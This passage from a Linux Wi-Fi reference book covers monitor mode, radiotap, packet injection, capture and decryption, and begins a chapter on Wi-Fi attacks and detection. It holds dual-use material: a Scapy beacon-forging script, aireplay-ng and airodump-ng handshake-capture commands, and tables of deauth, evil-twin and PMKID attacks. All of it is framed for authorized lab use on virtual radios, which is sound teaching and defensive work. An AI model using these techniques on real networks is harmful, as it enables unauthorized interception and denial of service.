| Scapy (`scapy.layers.dot11`) | craft/parse/inject any 802.11 frame in Python | `python3-scapy` | B.21 |
| `kismet` | passive wardriving + standing WIDS sensor | own apt repo (not in Debian main) | B.16 |
| `hostapd-mana`/`-wpe`, `eaphammer`, `wifiphisher` | evil-twin / enterprise-credential testing | build from source | — |

### In the lab

<!-- include-code: shell ../examples/tools/90-catalog.sh -->

```text
### aircrack-ng suite
$ aircrack-ng --help 2>&1 | sed -n "1,4p"

  Aircrack-ng 1.7  - (C) 2006-2022 Thomas d'Otreppe
  https://www.aircrack-ng.org

$ airmon-ng --help 2>&1 | sed -n "1,6p"

usage: airmon-ng <start|stop|check> <interface> [channel or frequency]

$ airodump-ng --help 2>&1 | sed -n "1,6p"

  Airodump-ng 1.7  - (C) 2006-2022 Thomas d'Otreppe
  https://www.aircrack-ng.org

  usage: airodump-ng <options> <interface>[,<interface>,...]

$ aireplay-ng --help 2>&1 | sed -n "1,8p"

  Aireplay-ng 1.7  - (C) 2006-2022 Thomas d'Otreppe
  https://www.aircrack-ng.org

  usage: aireplay-ng <options> <replay interface>

  Filter options:


### PMKID/handshake capture and conversion
$ hcxdumptool --version 2>&1 | head -2
hcxdumptool 6.3.5 (C) 2024 ZeroBeat
running on Linux kernel 7.3.8
$ hcxpcapngtool --version 2>&1 | head -2
hcxpcapngtool 6.3.5 (C) 2024 ZeroBeat

### WIDS / recon / injection frameworks
$ mdk4 --help 2>&1 | sed -n "1,10p"
MDK4 4.2 - "Awesome! Supports Proof-of-concept of WiFi protocol implementation vulnerability testing"
by E7mer, thanks to the author of MDK3 and aircrack-ng community.
MDK4 is a proof-of-concept tool to exploit common IEEE 802.11 protocol weaknesses.
IMPORTANT: It is your responsibility to make sure you have permission from the
network owner before running MDK4 against it.

This code is licenced under the GPLv3 or later

MDK4 USAGE:
mdk4 <interface> <attack_mode> [attack_options]
$ reaver 2>&1 | sed -n "1,6p"

Reaver v1.6.6 WiFi Protected Setup Attack Tool
Copyright (c) 2011, Tactical Network Solutions, Craig Heffner <cheffner@tacnetsol.com>

Required Arguments:
	-i, --interface=<wlan>          Name of the monitor-mode interface to use
$ wash 2>&1 | sed -n "1,4p"

Wash v1.6.6 WiFi Protected Setup Scan Tool
Copyright (c) 2011, Tactical Network Solutions, Craig Heffner

$ dpkg-query -W -f "bettercap \${Version}\n" bettercap
bettercap 2.33.0-1+deb13u2
$ bully 2>&1 | sed -n "1,5p"

  bully v1.4
  the fork that actually works!
  maintained by kimocoder - https://twitter.com/kimocoder


### helpers
$ macchanger --version 2>&1 | head -1
GNU MAC changer 1.7.0
$ nmap --version 2>&1 | head -2
Nmap version 7.95 ( https://nmap.org )
Platform: x86_64-pc-linux-gnu

### Scapy 802.11 layer (Python) is importable
$ python3 -c "from scapy.layers.dot11 import Dot11, Dot11Beacon, RadioTap; print(\"scapy dot11 OK:\", Dot11, Dot11Beacon)"
scapy dot11 OK: <class 'scapy.layers.dot11.Dot11'> <class 'scapy.layers.dot11.Dot11Beacon'>

### not packaged in Debian trixie (documented, not installed):
#   kismet (own apt repo), crda/regdbdump (obsolete since 4.15),
#   hostapd-mana / hostapd-wpe / eaphammer / wifiphisher (build from source)
kismet         not installed
crda           not installed
regdbdump      not installed
hostapd-mana   not installed
eaphammer      not installed
wifiphisher    not installed
```

## 15.13 Virtual radios: `mac80211_hwsim` and the lab

**Purpose.** `mac80211_hwsim` is a kernel module that creates fully virtual
802.11 radios sharing a software medium, so the whole cfg80211/mac80211 path,
`hostapd`, `wpa_supplicant`, `iwd` and NetworkManager can be exercised **with no
hardware and no RF**. It is how the kernel's own Wi-Fi tests run, and how every
output in this chapter was produced. **Package:** in-kernel
(`CONFIG_MAC80211_HWSIM=m`). A sibling, **`virt_wifi`**, wraps an existing
Ethernet/network as a fake Wi-Fi device for containers/VMs (no handshakes).

```sh
modprobe mac80211_hwsim radios=3    # phy0..phy2, each with wlan0..wlan2
```

The lab's `lab/wifi-env.sh` wraps this: it loads the module, brings the
interfaces up, and offers `wifi_ap`, `wifi_sta`, `wifi_sta_iwd`, `wifi_nm`,
`wifi_scan`, `wifi_monitor` and `wifi_stop` so a script can stand up an AP and a
station in a few lines (it is sourced by every `examples/tools/*.sh`).

**What is real on `mac80211_hwsim`** (verified while writing this chapter):
scanning; authentication and association; the **WPA2 and WPA3-SAE 4-way
handshake**; **OWE**; **PMF/802.11w**; `hostapd` as a full AP; **monitor mode and
frame injection** over the shared medium; CSA and deauth; 802.11s **mesh**; and
multiple radios in separate network namespaces.

**What is synthetic / not reproducible:** there is no PHY, so **bitrates/MCS,
RSSI/noise and most radiotap signal fields are emulated** (hwsim reports fixed
values); **DFS/radar**, real **regulatory TX-power enforcement**, interference,
retries and hidden-node effects do not occur; and real firmware behaviour is
absent. The lab proves the *software* path end-to-end — the control plane, the
handshakes, the tooling — not radio performance.

# 16. Everyday Tasks

```sh
# Scan and connect with NetworkManager
nmcli dev wifi list
nmcli dev wifi connect "MyNetwork" password "secret"
nmcli --ask dev wifi connect "Enterprise" ...   # prompts for 802.1X

# Connect with wpa_supplicant directly (headless)
wpa_passphrase "MyNetwork" "secret" > /etc/wpa_supplicant/wlan0.conf
wpa_supplicant -B -i wlan0 -c /etc/wpa_supplicant/wlan0.conf
dhclient wlan0   # or systemd-networkd / dhcpcd

# Connect with iwd
iwctl station wlan0 scan
iwctl station wlan0 get-networks
iwctl station wlan0 connect "MyNetwork"

# Bring up an access point
systemctl enable --now hostapd      # with /etc/hostapd/hostapd.conf from §13

# Inspect the live link
iw dev wlan0 link                   # BSSID, SSID, signal, bitrate
iw dev wlan0 station dump           # per-peer rate, MCS, signal, throughput
watch -n1 'iw dev wlan0 link'
```


# 17. Monitor Mode, Radiotap and Packet Injection

This chapter is the **mechanics** half of "how to intercept 802.11": putting a
radio where it can hear the air, understanding the metadata the driver prepends,
recording frames to disk, decrypting them when you hold the key, and transmitting
crafted frames back. The **frame formats** you will be looking at — the MAC
header, management/control/data bodies, information elements, the EAPOL
handshake and the radiotap byte layout — are Chapter 8; this chapter cross-refs
them and never redraws a bit field. The **analysis** of a saved capture, the
**replay** of one, and **debugging** the stack are Chapter 20. The offensive and
WIDS **tool catalog** (airodump-ng, hcxdumptool, Kismet, bettercap, mdk4) is
Chapters 18–19; here we cover the plumbing every one of those tools stands on.

Everything demonstrated runs against the lab's `mac80211_hwsim` virtual radios
(§17.8), never real RF. Capturing or injecting on a network you do not own or
are not authorized to assess is, in most jurisdictions, a crime (About This
Edition; §18 legal box).

## 17.1 Monitor mode

![Figure 17.1: what a managed interface delivers versus a monitor interface, and where radiotap is added](diagrams/ch17-monitor-vs-managed.svg)

**Why ordinary capture is not enough.** Run `tcpdump -i wlan0` on an associated
station and you see **Ethernet** frames: IPv4/IPv6/ARP to and from your host,
already decrypted and already stripped of their 802.11 header. That is all a
`managed` interface can give you, by design. The driver (or firmware) has:

1. **filtered** out every frame not addressed to your MAC (or a group you joined);
2. **validated and discarded** the FCS;
3. **decrypted** the payload with the pairwise/group key;
4. **de-aggregated** A-MSDU/A-MPDU and **converted** 802.11 → 802.3 (§10.3, §8.4.1).

So a managed capture shows none of the management plane (beacons, probes, auth,
assoc, deauth), none of the control plane (RTS/CTS/ACK/BlockAck), no 802.11
header, no QoS/sequence/retry bits, no other network's traffic, and no radio
metadata. The one exception is the **EAPOL 4-way handshake**, which rides a plain
EtherType (`0x888E`) and therefore *does* appear on a managed capture of your own
link (§8.8) — which is why handshake capture needs no special mode.

**Promiscuous is not monitor.** Promiscuous mode (`ip link set wlan0 promisc on`)
asks the MAC to stop filtering on destination address — useful on wired
Ethernet. On Wi-Fi it still gives you decrypted 802.3 frames for *your* BSS only;
it does **not** surface management/control frames, other BSSes, or radiotap. To
see raw 802.11 you need **monitor mode**, a distinct `nl80211` interface type
(`NL80211_IFTYPE_MONITOR`) in which the driver hands the host **every** frame the
PHY demodulates on the tuned channel, FCS and 802.11 header intact, each prefixed
with a **radiotap** header of receive metadata (§17.2, §8.7).

### Putting a card into monitor mode (the modern way)

The modern path is `iw`; `airmon-ng` is a convenience wrapper around exactly
these steps. Two shapes: convert the existing interface, or add a dedicated
monitor VIF beside it.

```sh
# (a) convert wlan0 in place (simplest; loses the managed interface)
ip link set wlan0 down
iw dev wlan0 set type monitor
ip link set wlan0 up
iw dev wlan0 set channel 36 HT40+          # tune band/width (see below)

# (b) add a dedicated monitor VIF (keep wlan0 managed if the driver allows)
iw phy phy0 interface add mon0 type monitor flags control otherbss
ip link set mon0 up
iw dev mon0 set channel 6                   # 2.4 GHz channel 6 = 2437 MHz
```

The **monitor flags** (`iw ... type monitor flags ...`) select what the driver
delivers: `none` (only good-FCS frames), `fcsfail` (keep bad-FCS frames too),
`control` (control frames), `otherbss` (frames of other BSSes — essential for a
survey), `cook`/`active`. `active` monitor means the card **ACKs** frames
addressed to the monitor's own MAC (an *active monitor*, supported by some
drivers via `NL80211_FEATURE_ACTIVE_MONITOR`); the default is passive. Check
support with `iw list` under **"Supported interface modes"** (must list
`monitor`) and the **"valid interface combinations"** (whether `monitor` may run
*alongside* `managed`/`AP`).

### Channel, width and hopping

A monitor hears only the channel it is tuned to. Set it explicitly:

```sh
iw dev mon0 set channel 6                   # 20 MHz, HT20
iw dev mon0 set channel 36 HT40+            # 40 MHz, control below (ch 36+40)
iw dev mon0 set freq 5955 160 5985          # 6 GHz: freq, width, center (Wi-Fi 6E)
```

To cover more than one channel with a single radio you must **hop** — a loop that
re-tunes every fraction of a second. This is inherently lossy (you miss whatever
lands on the other channels while you dwell), so a serious sensor uses several
radios, one per channel (§17.7). A minimal hopper:

```sh
for ch in 1 6 11 36 40 44 48; do
    iw dev mon0 set channel "$ch"; sleep 0.25
done
```

Kismet and airodump-ng hop for you; `wifi-ids.sh`/`wifi-recon.sh` in the repo
(Chapter 21) hop a monitor VIF for the WIDS of §18.8.

### airmon-ng, and the NetworkManager/supplicant conflict

For comparison, the aircrack-ng wrapper:

```sh
sudo airmon-ng start wlan0            # creates wlan0mon (a monitor VIF)
sudo airmon-ng check                  # list processes that will fight you
sudo airmon-ng check kill             # stop NetworkManager + wpa_supplicant
sudo airmon-ng stop wlan0mon          # tear it back down
```

`airmon-ng check kill` exists because **NetworkManager and `wpa_supplicant` will
retune or reset a monitor interface** as they manage the radio — the single most
common reason a capture mysteriously stops or the channel keeps changing. On a
modern system prefer, instead of killing everything, telling NetworkManager to
leave the device alone (`nmcli dev set wlan0 managed no`) and using a dedicated
VIF. In the lab there is no NetworkManager fighting you, so none of this applies.

### Which drivers support monitor and injection

Monitor + injection is a **driver/firmware** property, not a software one
(Chapter 11). SoftMAC drivers built on `mac80211` — `ath9k` (the reference),
`ath10k`/`ath11k`, `mt76` (mt7921/mt7612u), parts of `rtw88`/`rtl8xxxu`,
`iwlwifi` — generally support monitor, and many support injection. FullMAC
designs where the MAC lives in firmware (`brcmfmac` on many laptops/Raspberry Pi)
often monitor poorly and **cannot inject** at all; `nexmon` patches some Broadcom
firmware to add it. Always confirm with `iw list` and an injection self-test
(§17.3). The hardware table is §19.10.

**The always-available lab radio.** `mac80211_hwsim` registers fully-featured
SoftMAC radios with no hardware and no RF: monitor mode and injection work
exactly as on `ath9k`, over a shared software medium. This is what makes every
capture in this book reproducible (§17.8, §11, §15.13). Load it and add a
monitor:

```sh
modprobe mac80211_hwsim radios=4            # phy0..phy3, wlan0..wlan3
iw phy phy2 interface add mon0 type monitor
ip link set wlan2 down                      # free the PHY: a managed VIF on the
iw dev mon0 set channel 6                    #   same radio blocks the retune
ip link set mon0 up
```

::: note
**EBUSY when setting the channel.** `iw dev mon0 set channel N` returns
`Device or resource busy (-16)` if **another interface on the same PHY is up**
(the auto-created managed `wlanN`, or an AP). Bring that interface down —
`ip link set wlanN down` — or delete it (`iw dev wlanN del`) first. This bites
constantly on hwsim, where every radio gets a managed VIF by default.
:::

## 17.2 The radiotap header on capture

Every frame a monitor interface delivers is prefixed by a **radiotap**
pseudo-header describing *how it was received* — it is not part of the 802.11
frame and never goes on the air (§8.7 has the byte layout and the full field
table). On capture the useful fields are:

| radiotap field | Wireshark | what you read it for |
|---|---|---|
| Channel (freq + flags) | `radiotap.channel.freq` | which channel/band the frame was on |
| dBm Antenna Signal | `radiotap.dbm_antsignal` | per-frame RSSI (signal survey, rogue-AP signature) |
| Rate / MCS / VHT / HE | `radiotap.datarate`, `radiotap.mcs.index`, `radiotap.vht.*`, `radiotap.he.*` | the PHY/PPDU the frame used (§4.4) |
| Flags | `radiotap.flags.*` | FCS-present, **bad-FCS** (`radiotap.flags.badfcs==1`), WEP, short preamble |
| RX flags, Antenna, TSFT | `radiotap.rxflags`, `radiotap.antenna`, `radiotap.mactime` | antenna index, MAC timestamp |

Several fields are **synthesized by the driver/PHY**, not carried in the frame:
signal, noise, the decoded rate/MCS, A-MPDU delimiters. They tell you about the
radio's reception, which is exactly why a managed interface (which throws them
away) cannot give you a signal survey or a PHY breakdown.

::: note
**Synthetic radiotap on hwsim (§8.7.2, §8.9).** `mac80211_hwsim` has no real
PHY, so `radiotap.dbm_antsignal` is a **fixed** value (the lab reports about
−30 dBm near the AP, −29 dBm to the injection self-test) and the rate/MCS are
**emulated**, not measured. Channel, flags and the frame bytes themselves are
real. Anything that depends on true RF — real RSSI, genuine A-MPDU capture,
HE/EHT PHY detail, interference, retries — is **spec-only in the lab** and is
labelled as such. On real hardware these fields are live.
:::

## 17.3 Packet injection

**Injection** is transmitting a frame *you* built — radiotap TX header plus a raw
802.11 frame — out of a monitor interface. mac80211 takes the bytes, applies the
TX parameters from the radiotap header, and puts the frame on the air with no
association, no sequencing help (unless you ask), and no retransmission (unless
you ask). It is how test suites, `aireplay-ng`, `mdk4` and Scapy transmit; it is
also how deauth, beacon-flood and handshake-forcing attacks work (§18), which is
why **PMF/802.11w** (§9.6, §8.6.5) — which authenticates management frames —
defeats the management-frame ones.

### The TX radiotap header

For injection the radiotap header requests *how* to transmit (§8.7.3). The fields
that matter are **Rate**/**MCS** (pick the modulation) and **TX flags** (bit 15,
`IEEE80211_RADIOTAP_F_TX_*`):

| TX flag | value | effect |
|---|---|---|
| NOACK | `0x0008` | don't wait for/expect an ACK, don't retransmit |
| NOSEQ | `0x0010` | driver assigns the sequence number (don't use the frame's) |
| RTS / CTS | `0x0004` / `0x0002` | protect the transmission with RTS/CTS |

A frame injected with no radiotap at all (just `RadioTap()` with an empty present
map) is sent at the driver's default rate — fine for most testing.

### Testing that injection works

The quickest check is aireplay-ng's self-test, which transmits broadcast and
directed probes and reports whether the card injects and whether an AP answers:

```sh
sudo aireplay-ng --test mon0
```

In the lab, against a live hostapd AP on the same channel, this prints
`Injection is working!`, finds the AP, and reports every attack mode `OK`
(§17.8 shows the real output).

### Injecting with Scapy

Scapy is the most convenient forge-and-inject path (the catalog entry is §19.3;
the frame layers are `scapy.layers.dot11`). Build a radiotap header, stack the
802.11 frame on top, and `sendp()` it on the monitor interface:

```python
from scapy.all import RadioTap, Dot11, Dot11Beacon, Dot11Elt, sendp

bssid = "02:00:00:00:0b:ad"
beacon = (RadioTap() /
          Dot11(type=0, subtype=8, addr1="ff:ff:ff:ff:ff:ff",
                addr2=bssid, addr3=bssid) /
          Dot11Beacon(cap="ESS+privacy") /
          Dot11Elt(ID="SSID", info=b"lab-forged"))
sendp(beacon, iface="mon0", count=5, inter=0.1, verbose=0)   # lab only
```

The repo ships two helpers, both run against hwsim only: `inject-scapy.py`
forges a beacon and a deauth from scratch; `replay-scapy.py` re-injects frames
read from a pcap (§20.2). Full listings in Chapter 21.

<!-- include-code: python ../examples/capture/inject-scapy.py -->

### What a standard card cannot do

Injection does **not** bypass hardware or regulatory limits. A card cannot
transmit on a channel its regulatory domain forbids, cannot exceed its firmware's
TX power, and FullMAC cards usually cannot inject at all. mac80211 also gates
injection on the frame passing its own TX checks. The injection capability per
adapter is the single most important hardware fact for Chapters 18–19 and for a
WIDS sensor (§19.10).

## 17.4 Capturing to disk

Once a monitor VIF is up and tuned, recording is ordinary libpcap capture — the
only twist is the **link-layer type**.

### Link types (DLT / LINKTYPE)

| DLT | number | what it is | when you see it |
|---|---|---|---|
| `IEEE802_11_RADIOTAP` | 127 | radiotap header + 802.11 | the normal monitor capture (`0x7f`) |
| `IEEE802_11` | 105 | plain 802.11, no radio metadata | some drivers / stripped captures |
| `PPI` | 192 | Per-Packet Information + 802.11 | older Windows/AirPcap captures |
| `PRISM_HEADER` | 119 | legacy prism54 metadata | very old captures |

Monitor captures on Linux are almost always **DLT 127** (radiotap). `capinfos`
reports it as "IEEE 802.11 plus radiotap radio header"; tcpdump/Wireshark pick
the right dissector automatically.

### tcpdump

```sh
# write every frame to a pcap (classic pcap; DLT 127 radiotap)
sudo tcpdump -i mon0 -nn -s0 -U -w cap.pcap

# live, with the 802.11 header shown (-e) and a capture (BPF) filter
sudo tcpdump -i mon0 -e -s0 type mgt subtype beacon
sudo tcpdump -i mon0 -e 'wlan addr2 02:00:00:00:00:00'   # from one transmitter
```

`-s0` captures the whole frame, `-U` flushes each packet (so a reader sees it
live), `-e` prints the link-layer header. tcpdump's capture filters are the
802.11 BPF primitives (`type mgt|ctl|data`, `subtype`, `wlan [src|dst|addr1..4]`).
Note tcpdump's `-w` writes **classic pcap**, not pcapng.

### tshark and dumpcap (and ring buffers)

`dumpcap` is Wireshark's capture engine (tshark and the GUI call it); it writes
**pcapng** and can set monitor mode itself with `-I`:

```sh
# dumpcap: pcapng, ask it to enable monitor mode on the device
sudo dumpcap -i mon0 -I -w cap.pcapng

# ring buffer: 10 files of 50 MB each, oldest recycled (long sensor runs)
sudo dumpcap -i mon0 -b filesize:51200 -b files:10 -w ring.pcapng

# tshark: capture filter (-f, BPF, applied at capture) vs display filter (-Y)
sudo tshark -i mon0 -I -f 'type mgt' -w mgmt.pcapng
sudo tshark -i mon0 -Y 'wlan.fc.type_subtype==0x0c'      # live display filter
```

The **-f vs -Y distinction matters**: `-f` is a BPF *capture* filter (what
reaches disk — cheap, coarse, can't see decrypted/dissected fields); `-Y` is a
*display* filter over the full dissection (rich `wlan.*`/`eapol` fields, but every
frame was still captured). The display-filter language is Chapter 20.1 and
Annex B.8.

### Wireshark (GUI), capinfos

The Wireshark GUI opens a capture offline, or captures live on `mon0`, or on a
remote host over SSH (§17.7). `capinfos` summarizes any file — the first thing to
run on a capture someone hands you:

```sh
capinfos -c -s -d -u -E cap.pcap        # count, size, data size, duration, DLT
```

In the lab this reports, for a ~23 s session, the radiotap encapsulation, 338
frames and 63 kB (§17.8).

### airodump-ng

airodump-ng is the aircrack-ng capture front end: a live AP/client/channel survey
that also writes a pcap and, with `-c`/`--bssid`, targets one channel/BSSID to
capture a 4-way handshake. It is covered as a tool in §19.1–19.2; mechanically it
is a channel-hopping monitor capture with a WIDS-style display.

```sh
sudo airodump-ng -c 6 --bssid 02:00:00:00:00:00 -w hs mon0    # lab AP only
```

## 17.5 Capturing with decryption keys

A monitor capture of a protected network shows the 802.11 headers and the
management plane in clear, but the **data payloads stay encrypted** unless you
give the analyzer the key. Wireshark (and tshark) can decrypt in software if you
supply keys under **Protocols → IEEE 802.11 → Decryption keys**, or on the
command line:

```sh
# WPA2/WPA3 by passphrase+SSID (wpa-pwd) - needs the 4-way handshake in the file
tshark -r cap.pcap -o wlan.enable_decryption:TRUE \
       -o 'uat:80211_keys:"wpa-pwd","labpass123:lab-cap"' -Y 'ip'

# WEP (static key, hex)
tshark -r cap.pcap -o wlan.enable_decryption:TRUE \
       -o 'uat:80211_keys:"wep","0102030405"'
```

| Key type | UAT name | needs | notes |
|---|---|---|---|
| WEP | `wep` | the static key | trivially broken; the key is the finding (§18.3) |
| WPA/WPA2-PSK by passphrase | `wpa-pwd` | passphrase **+ SSID**, and the **4-way handshake** | derives the PTK from the captured ANonce/SNonce |
| WPA/WPA2-PSK by PMK | `wpa-psk` | the 256-bit PMK (hex) + handshake | same, if you precomputed the PMK |

**You must capture the 4-way handshake.** PSK decryption derives the per-session
PTK from the passphrase/PMK *plus* the ANonce, SNonce and MACs exchanged in the
handshake (§8.6.4). No handshake in the file → no PTK → no decryption, even with
the right passphrase. This is why airodump-ng/hcxdumptool target the handshake,
and why a deauth is used to force one (§18.2–18.3). Group-addressed traffic needs
the GTK, which is delivered (encrypted) in handshake message 3.

**Why WPA3/SAE and PMF resist this.** Under WPA3-SAE the PMK is **not** derivable
from the passphrase by an observer — SAE is a password-authenticated key exchange,
so capturing the handshake gives you nothing to offline-crack and nothing to
decrypt with (§9.4, §8.6.6). With **PMF** required, management frames are
authenticated, so you cannot deauth to force a re-handshake in the first place
(§8.6.5). Decryption-on-capture is therefore essentially a WPA2/WEP-era technique;
against a correctly configured WPA3 network it does not work, by design.

## 17.6 Capturing on the local host without monitor mode

Sometimes you cannot (or need not) go to monitor mode — a FullMAC card that
won't monitor, or you only care about *your own* host's view. There is no single
`btmon`-style firehose for Wi-Fi the way BlueZ has for HCI, but several
host-side sources together cover the control plane:

| Source | Command | sees |
|---|---|---|
| nl80211 events | `iw event -f -t` | your interface's deauth/disassoc (with reason), connect/roam, scan-done, regulatory changes |
| supplicant log | `wpa_supplicant -dd …`, `wpa_cli status verbose` | SME, auth/assoc, the 4-way handshake, key negotiation (§20.3) |
| AP log | `hostapd_cli` events, `hostapd -dd` | associations, EAPOL, deauths the AP sends |
| iwd | `iwmon` | iwd's own netlink monitor, decoded |
| mac80211 tracing | `trace-cmd`, `/sys/kernel/debug/tracing` | every mac80211/cfg80211 event in the kernel (§20.3) |
| mac80211 debugfs | `/sys/kernel/debug/ieee80211/phyN/` | per-station/phy counters, rates, keys |

`iw event` is the closest thing to a live host-side monitor of the 802.11
control plane, and it needs no monitor VIF:

```sh
iw event -f -t        # -f = full frame detail, -t = timestamps; Ctrl-C to stop
```

These are the subject of §20.3 (debugging the stack); they are listed here as the
non-monitor capture options.

## 17.7 Advanced capture

**Multiple channels at once.** One radio sees one channel. To watch several
without the gaps that hopping leaves, use several radios — in the lab, several
hwsim radios, one monitor VIF each, each pinned to a channel:

```sh
modprobe mac80211_hwsim radios=4
for i in 0 1 2; do
    iw phy "phy$i" interface add "mon$i" type monitor
    ip link set "wlan$i" down; ip link set "mon$i" up
done
iw dev mon0 set channel 1; iw dev mon1 set channel 6; iw dev mon2 set channel 11
```

**Remote capture.** Wireshark's `sshdump` and `ciscodump` extcap interfaces pull
a capture from a remote host; for an 802.11 sensor the portable path is plain SSH
piping tcpdump's stdout into local Wireshark:

```sh
ssh sensor 'tcpdump -i mon0 -U -s0 -w -' | wireshark -k -i -
```

**PCAP vs PCAPNG.** Classic **pcap** is one link type, microsecond timestamps,
no metadata. **pcapng** is the modern default: multiple interfaces per file,
**nanosecond** timestamps, per-packet and per-file **comments**, capture
conditions, and name resolution blocks. dumpcap/tshark/Wireshark write pcapng;
tcpdump writes pcap. Convert and annotate with `editcap` (§20.1):

```sh
editcap -F pcapng cap.pcap cap.pcapng               # pcap -> pcapng
editcap -a 42:"forced deauth here" cap.pcapng out.pcapng   # per-packet comment
capinfos -S cap.pcapng                              # start/end, incl. nanoseconds
```

**GPS and standing sensors.** For wardriving/geolocated capture, **Kismet** ties
each frame to a GPS fix (via `gpsd`) and runs as a long-lived multi-radio sensor
with logging and alerts — the pragmatic choice for a permanent WIDS (§18.8,
§19.1/19.9). That is tool territory (Chapter 19); mechanically it is multi-radio
monitor capture plus a database.

## 17.8 Real captures from the lab

The repo's `examples/capture/run.sh` drives the whole chapter on four
`mac80211_hwsim` radios in one VM boot: `phy0/wlan0` runs a WPA2 hostapd AP on
channel 6, `phy1/wlan1` a `wpa_supplicant` station, `phy2→mon0` captures and
injects, `phy3→mon1` observes a replay (§20.2). It captures a session with
tcpdump **and** dumpcap, decodes it (§20.1), carves the 4-way handshake, and
replays it. Results land in `results/capture-*.txt` and `results/replay-*.txt`,
with a trimmed sample in `examples/capture/samples/lab-wifi.pcapng`
(90 frames, pcapng). Run it with `make lab EX="capture"`.

<!-- include-code: bash ../examples/capture/run.sh -->

**Monitor VIF on channel 6, and the EBUSY fix in practice:**

```text
$ ip link set wlan2 down
$ ip link set wlan3 down
$ iw dev mon0 set channel 6
$ iw dev mon0 info
Interface mon0
	type monitor
	wiphy 2
	channel 6 (2437 MHz), width: 20 MHz (no HT), center1: 2437 MHz
	txpower 20.00 dBm
```

**What tcpdump recorded, and the injection self-test** (`capture-session.txt`):

```text
$ capinfos -c -s -d -u -E /tmp/wifi/lab-wifi.pcap
File encapsulation:  IEEE 802.11 plus radiotap radio header
Number of packets:   338
File size:           63 kB
Capture duration:    22.937633 seconds

$ aireplay-ng --test mon0
Injection is working!
Found 1 AP
02:00:00:00:00:00 - channel: 6 - 'lab-cap'
Attack -0:           OK
Attack -1 (open):    OK
Attack -1 (psk):     OK
Attack -2/-3/-4/-6:  OK
Attack -5/-7:        OK
```

The radiotap **signal is synthetic** here (hwsim reports a fixed −30/−29 dBm);
on real hardware it is the measured RSSI. What the capture actually contains —
beacons, the two 4-way handshakes, the deauth, data frames — is decoded in §20.1.


# 18. Wi-Fi Attacks and Intrusion Detection

The 802.11 management plane is unauthenticated by default, so most classic
attacks are cheap and loud — and therefore **detectable**. This chapter is the
attack half of the security reference: it catalogs the attack families, the
protocol and implementation flaws behind them (with CVEs), what each looks like
to a Linux host or sensor, and the structural defenses that retire whole
classes at once. The **tools** that perform or test each attack are cataloged
in Chapter 19; this chapter describes the *mechanics, CVEs and detection*, and
cross-references §19.N for the tool itself.

![Figure 18.1: Wi-Fi attack classes, where each is observable, and the detection path](diagrams/ch18-ids-pipeline.svg)

::: note
**Authorized use only — the legal line.** Everything here is for engineers who
operate, test and defend networks they **own or are explicitly authorized to
assess**. Capturing, injecting, deauthenticating or cracking on networks you do
not control is, in most jurisdictions, a criminal offence: in France, the Code
pénal *atteintes aux systèmes de traitement automatisé de données* —
art. 323-1 (unauthorized access/maintenance), 323-2 (impairing operation, which
covers deauth/jamming) and 323-3 (data interference), with penalties of several
years' imprisonment and heavy fines; equivalents exist elsewhere (US CFAA
18 U.S.C. §1030, UK Computer Misuse Act 1990). Every offensive demonstration in
this book runs **only against the lab's own `mac80211_hwsim` virtual radios**
(§19.10, §22) — never a real network, never someone else's. Possession of the
tools is legal and normal for a defender; using them without authorization is
not.
:::

## 18.1 A taxonomy of Wi-Fi attacks

The attacks fall into five goals — deny, impersonate, recover keys, downgrade,
and exploit a bug. The tables below are the map; §18.2–§18.7 take each family in
depth, and §18.9 is the consolidated tool→attack→CVE→mitigation matrix.

**Availability — deauth, disassoc, floods, jamming (§18.2).**

| Attack | Mechanism | Detection hook |
|---|---|---|
| **Deauthentication flood** | spoof Deauth/Disassoc frames as the AP or client to drop stations (and force a handshake capture) | bursts of deauth/disassoc, often from a spoofed BSSID; **PMF** blocks it entirely |
| **Authentication / association flood** | exhaust an AP's client/state table with many (random) MACs | high new-association rate from many addresses |
| **Beacon / SSID flood** | advertise hundreds of fake SSIDs (mdk4) | implausible count of new BSSIDs on a channel |
| **CSA / Quiet-IE abuse** | inject a Channel Switch Announcement or Quiet element to push or mute clients | unexpected CSA/Quiet IE from a non-AP source |
| **RF jamming** | raw energy or a CTS-flood to deny the channel (not a Linux software tool) | noise floor rises; few/no frames decode |

**Rogue and impersonation (§18.4).**

| Attack | Mechanism | Detection hook |
|---|---|---|
| **Evil twin / rogue AP** | stand up an AP cloning a legitimate SSID (and BSSID) to lure clients | a second BSSID/channel for a known SSID; signal/PHY anomalies |
| **KARMA / MANA** | answer every probe-request SSID so clients auto-join | one AP claiming many SSIDs; probe-response storm |
| **Captive-portal / credential phish** | evil twin + fake login (wifiphisher) | rogue AP + unexpected portal |
| **802.1X rogue authenticator (hostapd-wpe / eaphammer)** | capture EAP (MSCHAPv2) challenge/response for offline crack | rogue AP offering your enterprise SSID |

**Confidentiality — key and handshake attacks (§18.3).**

| Attack | Mechanism | Detection hook |
|---|---|---|
| **WPA(2) handshake capture + offline crack** | capture the 4-way handshake (often after a deauth), brute-force a weak PSK offline | the deauth burst that precedes it; SAE defeats the crack |
| **PMKID attack** | request the PMKID from message 1 — no client needed — then crack offline | association/EAPOL to the AP from an unknown client |
| **WEP cracking** | collect IVs (inject ARP to speed it) and recover the static key | huge frame/injection volume; WEP itself is the finding |

**Setup, downgrade and side channels (§18.4–§18.7).**

| Attack | Mechanism | Detection hook |
|---|---|---|
| **WPS PIN (Reaver / Pixie-Dust)** | online or offline recovery of the 8-digit PIN (effective keyspace tiny) | repeated WPS EAP exchanges; disable WPS |
| **Security downgrade** | force a mixed WPA2/WPA3 or OWE-transition client onto the weaker mode | RSN element advertising a weaker AKM than expected |
| **KRACK (2017)** | force nonce/key reinstallation by replaying handshake msg 3 (and others) | patched clients/APs immune; retransmitted msg-3 pattern |
| **Dragonblood (2019)** | timing/cache side channel and DoS on early SAE/EAP-pwd | patched hostapd/wpa_supplicant immune |
| **Kr00k (2019)** | some chips encrypt buffered frames with an all-zero key after disassoc | firmware/driver fix; vendor-specific |
| **FragAttacks (2021)** | aggregation/mixed-key/fragment-cache design + implementation flaws | patched stacks immune |

## 18.2 Availability attacks: deauth, disassoc and floods

**The unauthenticated-management problem.** Before WPA3/PMF, Deauthentication
and Disassociation are plain management frames with no cryptographic
protection. An attacker in range forges one "from" the AP (or the client) and
the victim tears down its association. A continuous stream is the classic
*deauth flood*: it denies service and, more usefully to an attacker, forces the
client to reconnect — producing a fresh 4-way handshake to capture (§18.3). In
Linux terms the attacker transmits these from a monitor VIF via injection
(§17.3); the tool is `aireplay-ng --deauth` or `mdk4 d` (§19.5).

**The 2017+ "unauthenticated deauth" reality.** Deauth remains effective against
any network without **802.11w (PMF)** — still the majority of WPA2 deployments —
